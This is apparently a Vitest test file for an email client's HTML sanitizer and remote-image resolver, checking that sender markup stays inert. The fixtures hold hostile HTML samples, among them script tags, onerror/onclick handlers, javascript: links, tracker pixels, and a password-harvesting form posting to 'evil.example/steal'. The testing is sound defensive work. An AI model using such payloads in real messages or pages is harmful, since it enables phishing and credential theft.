// @vitest-environment jsdom
/**
 * O4-04 · sender HTML is data. Legitimate markup survives; scripts, handlers,
 * forms, remote resources and navigation do not reach the frame.
 */
import { describe, expect, it } from 'vitest'
import { alternateImageHost, emailBaseUrl, emailRemoteImages, resolveEmailImages, sanitizeEmailHtml } from '../src/client/safe-email.ts'

/** Whether the serialized document still mentions a URL. */
function mentions(html: string, needle: string): boolean {
  return html.includes(needle)
}

describe('sanitizeEmailHtml', () => {
  it('keeps legitimate email markup and its inlined images', () => {
    const safe = sanitizeEmailHtml('<p style="color:#333">Hola <b>cliente</b></p><img src="data:image/png;base64,AAAA" alt="logo"><table><tr><td>Total</td></tr></table>')

    expect(safe).toContain('<p style="color:#333">Hola <b>cliente</b></p>')
    expect(safe).toContain('src="data:image/png;base64,AAAA"')
    expect(safe).toContain('<table>')
    expect(safe).toContain('Content-Security-Policy')
    expect(safe).toContain("default-src 'none'")
  })

  it('removes scripts, handlers, forms and controls so nothing can act', () => {
    const safe = sanitizeEmailHtml([
      '<script>alert(1)</script>',
      '<img src="data:image/png;base64,AAAA" onerror="alert(2)">',
      '<form action="https://evil.example/steal"><input name="password"><button>Aprobar</button></form>',
      '<a href="javascript:alert(3)">Aprobar envío</a>',
      '<div onclick="alert(4)" style="position:fixed;inset:0;z-index:99999">tapando</div>',
    ].join(''))

    expect(safe).not.toContain('<script')
    expect(safe).not.toContain('onerror')
    expect(safe).not.toContain('onclick')
    expect(safe).not.toContain('<form')
    expect(safe).not.toContain('<input')
    expect(safe).not.toContain('<button')
    expect(safe).not.toContain('javascript:')
    // The text stays readable; only the action is gone.
    expect(safe).toContain('Aprobar envío')
    expect(safe).toContain('tapando')
  })

  it('drops remote resources and documents that could replace the frame', () => {
    const safe = sanitizeEmailHtml([
      '<base href="https://evil.example/">',
      '<link rel="stylesheet" href="https://evil.example/x.css">',
      '<img src="https://tracker.example/pixel.png" srcset="https://tracker.example/2x.png 2x">',
      '<iframe src="https://evil.example/frame"></iframe>',
      '<object data="https://evil.example/x.swf"></object>',
      '<video src="https://evil.example/x.mp4" poster="https://evil.example/p.jpg"></video>',
      '<a href="https://evil.example/">Ver pedido</a>',
    ].join(''))

    expect(safe).not.toContain('https://tracker.example')
    expect(safe).not.toContain('https://evil.example')
    expect(safe).not.toContain('<base')
    expect(safe).not.toContain('<link')
    expect(safe).not.toContain('<iframe')
    expect(safe).not.toContain('<object')
    expect(safe).not.toContain('<video')
    expect(mentions(safe, 'srcset')).toBe(false)
    expect(safe).toContain('Ver pedido')
  })

  it('keeps in-page anchors and strips their destination otherwise', () => {
    const safe = sanitizeEmailHtml('<a href="#detalle">Detalle</a><a href="https://evil.example">Fuera</a>')
    expect(safe).toContain('href="#detalle"')
    expect(safe).not.toContain('https://evil.example')
  })
})

describe('remote images fetched through the Host', () => {
  it('lists each absolute http(s) image once and ignores inlined ones', () => {
    const sources = emailRemoteImages([
      '<img src="https://img.example/a.png">',
      '<img src="https://img.example/a.png">',
      '<img src="http://img.example/b.jpg">',
      '<img src="data:image/png;base64,AAAA">',
      '<img src="cid:logo">',
      '<img>',
    ].join(''))

    expect(sources).toEqual(['https://img.example/a.png', 'http://img.example/b.jpg'])
  })

  it('inlines the fetched bytes and leaves the rest untouched', () => {
    const html = [
      '<img src="https://img.example/a.png" alt="A">',
      '<img src="https://img.example/blocked.png" alt="B">',
    ].join('')
    const resolved = resolveEmailImages(html, new Map([['https://img.example/a.png', 'data:image/png;base64,AAAA']]))

    expect(resolved).toContain('src="data:image/png;base64,AAAA"')
    expect(resolved).toContain('alt="B"')
    // A resolved document still passes the same inert sanitizer.
    const safe = sanitizeEmailHtml(resolved)
    expect(safe).toContain('src="data:image/png;base64,AAAA"')
    expect(safe).not.toContain('img.example')
  })

  it('resolves a relative image against the base the message declares', () => {
    const html = '<base href="https://sicop.go.cr/sicop/"><img src="imagenes/logo.png" alt="sicop">'

    expect(emailBaseUrl(html)).toBe('https://sicop.go.cr/sicop/')
    expect(emailRemoteImages(html)).toEqual(['https://sicop.go.cr/sicop/imagenes/logo.png'])
  })

  it('resolves a relative base against the sender origin', () => {
    const html = '<base href="/app/"><img src="sicopico.ico" alt="sicop">'

    expect(emailBaseUrl(html, 'https://sicop.go.cr/')).toBe('https://sicop.go.cr/app/')
    expect(emailRemoteImages(html, 'https://sicop.go.cr/app/')).toEqual(['https://sicop.go.cr/app/sicopico.ico'])
  })

  it('uses the supplied base when the message declares none', () => {
    const html = [
      '<img src="/logo.png">',
      '<img src="//cdn.example/a.png">',
      '<img src="https://x.example/b.png">',
    ].join('')

    expect(emailRemoteImages(html, 'https://sicop.go.cr/')).toEqual([
      'https://sicop.go.cr/logo.png',
      'https://cdn.example/a.png',
      'https://x.example/b.png',
    ])
  })

  it('takes the first srcset candidate when the image carries no src', () => {
    expect(emailRemoteImages('<img srcset="/a.png 1x, /b.png 2x">', 'https://m.example/'))
      .toEqual(['https://m.example/a.png'])
  })

  it('inlines a resolved relative source and drops its remote srcset', () => {
    const resolved = resolveEmailImages(
      '<img src="/logo.png" srcset="/logo-2x.png 2x">',
      new Map([['https://m.example/logo.png', 'data:image/png;base64,AAAA']]),
      'https://m.example/',
    )

    expect(resolved).toContain('src="data:image/png;base64,AAAA"')
    expect(resolved).not.toContain('logo-2x.png')
  })

  it('toggles the host when the bare domain does not serve the image', () => {
    expect(alternateImageHost('https://sicop.go.cr/app/sicopico.ico')).toBe('https://www.sicop.go.cr/app/sicopico.ico')
    expect(alternateImageHost('https://www.sicop.go.cr/app/sicopico.ico')).toBe('https://sicop.go.cr/app/sicopico.ico')
    expect(alternateImageHost('https://mail.example.com/logo.png')).toBeNull()
    expect(alternateImageHost('no-es-una-url')).toBeNull()
  })

  it('hides an image whose source could not be fetched', () => {
    expect(sanitizeEmailHtml('<img alt="sicop">')).toContain('img:not([src])')
  })
})
